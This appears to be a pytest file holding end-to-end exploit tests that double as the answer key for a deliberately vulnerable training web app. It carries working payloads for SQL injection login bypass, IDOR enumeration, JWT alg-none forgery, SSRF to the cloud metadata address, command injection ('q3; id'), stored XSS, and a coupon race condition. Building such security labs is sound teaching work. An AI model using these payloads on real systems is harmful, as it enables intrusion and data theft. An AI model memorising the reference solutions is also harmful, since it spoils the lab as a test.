"""
End-to-end exploit tests = reference solutions.

These double as the canonical solve for each exemplar lab, so they are the
answer key AND a regression guard that the vulnerability still behaves as the
teaching material describes. They are skipped unless VULNLAB_URL points at a
running instance:

    VULNLAB_URL=http://127.0.0.1:8080 pytest tests/test_integration.py

(Spin the stack up first: `docker compose up --build`.)
"""
from __future__ import annotations

import base64
import concurrent.futures
import json
import os

import httpx
import pytest

BASE = os.getenv("VULNLAB_URL")
pytestmark = pytest.mark.skipif(not BASE, reason="set VULNLAB_URL to run e2e")


def _login(client, username, password):
    r = client.post("/api/auth/login", json={"username": username, "password": password})
    r.raise_for_status()
    return r.json()["access_token"]


def test_sqli_auth_bypass():
    with httpx.Client(base_url=BASE, timeout=10) as c:
        r = c.post("/lab/sqli-login-bypass/login",
                   json={"username": "admin'--", "password": "x"})
        assert r.json().get("authenticated_as") == "admin"
        s = c.get("/api/labs/sqli-login-bypass/status").json()
        assert s["solved"] is True


def test_idor_cross_tenant():
    with httpx.Client(base_url=BASE, timeout=10) as c:
        tok = _login(c, "alice", "password1")
        h = {"Authorization": f"Bearer {tok}"}
        # walk order ids until we read one that is not alice's
        for oid in range(1, 10):
            r = c.get(f"/lab/idor-orders/orders/{oid}", headers=h)
            if r.status_code == 200 and r.json()["username"] != "alice":
                break
        assert c.get("/api/labs/idor-orders/status").json()["solved"] is True


def test_jwt_alg_none():
    header = base64.urlsafe_b64encode(b'{"alg":"none","typ":"JWT"}').rstrip(b"=").decode()
    payload = base64.urlsafe_b64encode(b'{"role":"admin","sub":"attacker"}').rstrip(b"=").decode()
    forged = f"{header}.{payload}."
    with httpx.Client(base_url=BASE, timeout=10) as c:
        r = c.get("/lab/jwt-alg-none/admin", headers={"Authorization": f"Bearer {forged}"})
        assert "flag" in r.json()


def test_ssrf_metadata():
    with httpx.Client(base_url=BASE, timeout=10) as c:
        r = c.post("/lab/ssrf-webhook/test",
                   json={"url": "http://169.254.169.254/latest/meta-data/"})
        assert "ami-id" in r.json()["body"]


def test_cmdi():
    with httpx.Client(base_url=BASE, timeout=15) as c:
        r = c.post("/lab/cmdi-report-export/export",
                   json={"report_name": "q3; id"})
        assert "uid=" in r.json()["stdout"]


def test_stored_xss_filter_bypass():
    with httpx.Client(base_url=BASE, timeout=10) as c:
        c.post("/lab/stored-xss-reviews/review_filtered",
               json={"product_id": 1, "body": "<svg onload=alert(1)>"})
        r = c.get("/lab/stored-xss-reviews/render/1")
        assert "onload" in r.text
        assert c.get("/api/labs/stored-xss-reviews/status").json()["solved"] is True


def test_coupon_race():
    """Fire concurrent redemptions to overrun the per-user limit of 1."""
    with httpx.Client(base_url=BASE, timeout=10) as c:
        c.post("/api/labs/logic-coupon-race/reset")
        tok = _login(c, "bob", "hunter2")

    def redeem(_):
        # A fresh client per thread so the burst really is concurrent and
        # lands inside the check-then-act window.
        with httpx.Client(base_url=BASE, timeout=10) as c:
            return c.post(
                "/lab/logic-coupon-race/redeem",
                headers={"Authorization": f"Bearer {tok}"},
                json={"code": "WELCOME10"},
            ).status_code

    with concurrent.futures.ThreadPoolExecutor(max_workers=8) as pool:
        list(pool.map(redeem, range(8)))

    with httpx.Client(base_url=BASE, timeout=10) as c:
        assert c.get("/api/labs/logic-coupon-race/status").json()["solved"] is True


def test_storefront_orders_are_scoped():
    """The UI's safe order endpoint only ever returns the caller's orders."""
    with httpx.Client(base_url=BASE, timeout=10) as c:
        assert c.get("/api/storefront/orders").status_code == 401
        tok = _login(c, "alice", "password1")
        r = c.get("/api/storefront/orders", headers={"Authorization": f"Bearer {tok}"})
        assert r.status_code == 200
        orders = r.json()["orders"]
        assert orders
        assert all("alice" in (o.get("ship_to") or "") for o in orders)


def test_storefront_ui_is_served():
    with httpx.Client(base_url=BASE, timeout=10) as c:
        r = c.get("/ui/")
        assert r.status_code == 200
        assert "NimbusMart" in r.text
        assert c.get("/api/storefront/products").json()["products"]
